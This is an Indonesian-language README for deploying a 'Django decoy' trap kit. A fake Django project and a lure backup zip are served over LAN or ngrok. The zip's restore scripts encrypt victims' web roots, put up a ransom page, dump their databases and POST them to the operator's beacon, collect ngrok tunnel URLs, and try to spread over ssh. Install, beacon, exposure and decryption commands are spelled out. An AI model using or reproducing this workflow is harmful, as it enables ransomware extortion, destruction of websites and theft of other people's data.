# Jebakan "Django decoy" — cara pasang di laptop teman

Isi paket ini = folder `traps/` (skrip & aset). Copy ke **root repo TrailGearRent**
(setelah `git clone`), lalu jalankan 3 perintah di bawah.

## 1. Ekstrak ke root repo
```
cd ~/Documents/GitHub/TrailGearRent      # repo hasil clone
unzip ~/traps_bundle_20251227.zip         # -> menambah folder traps/
```
> Catatan: `traps/` sengaja tidak masuk git (`.gitignore`), jadi ambil dari paket ini.
> Route Django (`config/api_compat.py`) membaca `traps/django_site/`;
> kalau folder itu belum ada, `/api/*` hanya menjawab fallback.

## 2. Pasang
```
chmod +x traps/install_traps.sh
./traps/install_traps.sh                 # otomatis: IP LAN, port 8080
# atau: ./traps/install_traps.sh 10.46.241.151 8080 django_api_backup_20251226
```
Yang dikerjakan:
1. build zip umpan (`traps/dist/<nama>.zip`) dengan beacon = IP kamu, **key acak per mesin**
2. tulis project "Django" palsu (40 file: manage.py, config/settings.py, accounts/, catalog/, rentals/, .venv stub, logs/django.log) ke `traps/django_site/`
3. kalau `/var/www/html` bisa ditulis: tulis juga ke `/var/www/html/api` +
   `/var/www/html/backup/<nama>.zip` + `/var/www/html/robots.txt`

## 3. Jalankan layanan
```
# beacon (wajib; di sini key korban tercatat)
python3 traps/beacon_server.py --port 8080 --dir traps/dist --log traps/beacon.log

# Django ke LAN -> route /robots.txt, /backup/, /api/... ikut aktif
./scripts/serve_lan.sh
```
Apache (opsional, kalau mau :80 juga melayani):
```
a2enconf django-api    # conf /etc/apache2/conf-available/django-api.conf (Options -Indexes + Header X-Backup)
apache2ctl graceful
apache2ctl graceful
```

## 4. Uji
```
curl -sI http://IP:8080/django_api_backup_20251226.zip      # 200
curl -s  "http://IP:8080/beacon?h=x&u=y&k=abababababababababababababababab"   # ok
curl -s  http://IP:8000/api/.env | head -5                  # DJANGO_SECRET_KEY=... DB_NAME=trailgear_api
curl -s  http://IP:8000/api/settings.py | head -5           # Django settings for trailgear-api project
curl -sI http://IP:8000/api/api/v1/users/ | grep -i x-backup # X-Backup: /backup/django_api_backup_20251226.zip
curl -s  http://IP:8000/api/api/v1/users/                   # DRF: count=0 + ajakan restore
curl -s  http://IP:8000/backup/                             # link zip
tail -f traps/beacon.log                                    # korban masuk: host=… user=… key=…
```

## 5. Setelah korban kena
Key tercatat di `traps/beacon.log` (kolom `key=`), atau dari file
`<webroot>/_RANSOM_NOTE_TrailGear.txt` di laptop korban. Dekripsi:
```
python3 traps/decrypt.py <folder> <key_32hex>                     # Linux
.\traps\decrypt.ps1 -Key <key_32hex> -Root "$env:USERPROFILE"     # Windows
```

## 5b. Yang dikunci: WEBSITE lawan, bukan folder home
`restore.sh`/`restore.py` (dan `restore.cmd`/`lock.ps1` di Windows) sekarang:
1. cari **web root** otomatis: `cwd`, `~/public_html`, `~/www`, `~/htdocs`, `~/site`,
   `~/app`, `~/Documents/GitHub/*`, `/var/www/html`, `/srv/www`, `/usr/share/nginx/html`,
   `/opt/lampp/htdocs`, `C:\inetpub\wwwroot`, `C:\xampp\htdocs`, `C:\laragon\www`, dst.
   (deteksi dari adanya `index.html|index.php|wp-config.php|artisan|manage.py|package.json`)
2. enkripsi file web (`.html .php .js .css .json .svg .png .jpg .woff .xml .txt .md .map ...`)
   → `*.tg_locked` (maks 800 file, skip `node_modules/vendor/.git/.next/...`)
3. timpa `index.*` dengan **halaman ransom** yang **menampilkan dump database** (isi tabel
   asli lawan, <pre> dibatasi 12 KB) + tulis `_RANSOM_NOTE_TrailGear.txt` & `dump_*.sql` di web root
   (index asli tersimpan sebagai `index.*.tg_locked`)
4. **dump database**: baca `.env` / `wp-config.php` / `database.yml` di web root
   → `mysqldump` / `pg_dump` / sqlite `.iterdump()` → **POST ke `:8080/upload`** → file masuk `traps/loot/`
5. **remote**: kalau situs lawan di balik ngrok, URL-nya diambil dari `127.0.0.1:4040/api/tunnels`
   (atau `~/.config/ngrok/ngrok.yml`) dan dikirim ke beacon (`target=`).
   `TRAILGEAR_TARGETS=user@host,host2` (env) → coba `ssh` + jalankan payload yang sama di sana.
6. (ransom lama yang mengunci Documents/Desktop/Downloads/Pictures sudah dihapus — target khusus web root)

Kalau web-nya di-tunnel ngrok dari mesin yang sama, langkah 1–3 sudah cukup:
lock web root lokal = situs publiknya ikut ter-ransom.

Uji cepat tanpa menyentuh host asli:
```
TRAILGEAR_WEBROOTS=/tmp/atk/site ./restore.sh    # batasi target ke folder itu
./traps/simulate.sh                              # bikin web palsu + sqlite, lalu restore
```
Hasil dump DB korban: `traps/loot/<timestamp>_<host>_<nama>.sql`
(lihat juga baris `[UPLOAD]` di `traps/beacon.log`).

## 5c. Pakai ngrok (1 tunnel cukup, tidak perlu 8081)
Cukup **satu perintah** — zip umpan ikut dibuild otomatis:
```
./scripts/ngrok_dev.sh
```
Yang terjadi:
1. nyalakan `ngrok http 8000` (token dari `.env` → `NGROK_AUTHTOKEN=...`)
2. ambil URL publik dari API lokal `127.0.0.1:4040`
3. set `DJANGO_ALLOWED_HOSTS` + `DJANGO_CSRF_TRUSTED_ORIGINS` untuk host ngrok itu
4. **build ulang zip umpan** dengan `beacon = URL ngrok` (key acak per mesin) →
   `traps/dist/<nama>.zip` (+ salin ke `/var/www/html/backup/` kalau bisa ditulis)
5. jalankan Django (`manage.py runserver 127.0.0.1:8000`)

Zip **tidak** dibekukan di repo (`traps/dist/*.zip` di-ignore): setiap kali ngrok jalan,
zip dibuat ulang dengan URL ngrok yang sedang aktif — jadi tidak ada URL "milik orang lain"
yang nyangkut. Kalau ngrok mati/URL berubah, cukup jalankan `ngrok_dev.sh` lagi.

`/beacon` dan `/upload` dilayani Django (`config/api_compat.py`) → lure, `/backup/<zip>`,
beacon, dan upload dump semuanya lewat satu port :8000 (tidak perlu 8080/8081).
Payload (`restore.py`) otomatis pakai `https://…` (ada `_base()`); URL ngrok lawan yang
terdeteksi (`127.0.0.1:4040/api/tunnels`) ikut tercatat di `target=`.
Cek isi zip: `unzip -p traps/dist/<nama>.zip '*/restore.py' | grep '^BEACON'`

## Isi paket
```
traps/
├── install_traps.sh        <- skrip pasang ini
├── build_linux_auto.py     <- builder zip umpan (README Django + skrip restore/launcher)
├── django_decoy.py         <- generator project "Django" palsu (40 file: manage.py, config/settings.py, accounts/, catalog/, rentals/, .venv stub, logs/django.log)
├── beacon_server.py        <- penerima beacon + /upload + server zip (rate limit, validasi key)
├── decrypt.py / decrypt.ps1
├── simulate.sh / pentest_sim.sh
├── src/payload_web.py      <- payload Linux (web-root lock + DB dump + ngrok)
├── src/lock.ps1            <- payload Windows
├── django_site/            <- hasil generate (dibuat ulang saat install)
└── dist/                    <- zip umpan (dibuild oleh ngrok_dev.sh / install_traps.sh; di-ignore git)
```
